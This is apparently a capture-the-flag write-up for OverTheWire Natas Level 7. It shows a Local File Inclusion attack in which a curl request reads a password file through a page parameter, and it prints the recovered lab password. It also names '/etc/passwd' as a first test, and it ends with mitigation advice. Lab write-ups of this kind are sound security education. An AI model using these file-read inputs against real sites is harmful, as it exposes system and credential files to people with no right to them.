# OverTheWire Natas — Level 7

**Platform:** OverTheWire Natas (free web wargame — no account, no payment)
**Lab type:** Web security / Local File Inclusion (LFI)
**Difficulty:** Beginner
**Solved:** 9 December 2026
**Connection:** `http://natas7.natas.labs.overthewire.org/` (password from Level 6)

## Objective

Find the password for natas8. The page has two links, Home and About.

## Solution

1. Log in as `natas7` (password from Level 6). The links are:
   ```
   index.php?page=home
   index.php?page=about
   ```
   The `page` parameter is included directly by the server — a Local File Inclusion.
2. The page source hints the password is in `/etc/natas_webpass/natas8`. Request it through the `page` parameter:
   ```
   curl -u natas7:<password> "http://natas7.natas.labs.overthewire.org/index.php?page=/etc/natas_webpass/natas8"
   ```
   The file contents are printed into the page:
   ```
   ugXL95KQmUAJJj6bMezOlBNDyI9Imwkc
   ```

## Result

Password for natas8: `ugXL95KQmUAJJj6bMezOlBNDyI9Imwkc` — verified by logging in as natas8 (HTTP 200).

## Practical Explanation

- **LFI turns a page parameter into a file reader:** when user input is passed to `include()` without validation, any file the web server can read can be displayed — including the password files in `/etc/natas_webpass/`.
- **The hint was in the page:** the HTML comment named the exact file; the `page` parameter was the way to read it.

## Lessons Learned

- A `?page=` (or `file=`, `template=`) parameter that loads local pages is the classic LFI signal.
- Absolute paths work: `page=/etc/passwd` is the standard first test.

## Mitigation

- Never pass user input to `include()`/`require()` unvalidated; use an allowlist of page names.
- Keep sensitive files unreadable by the web-server user, and outside the web root.
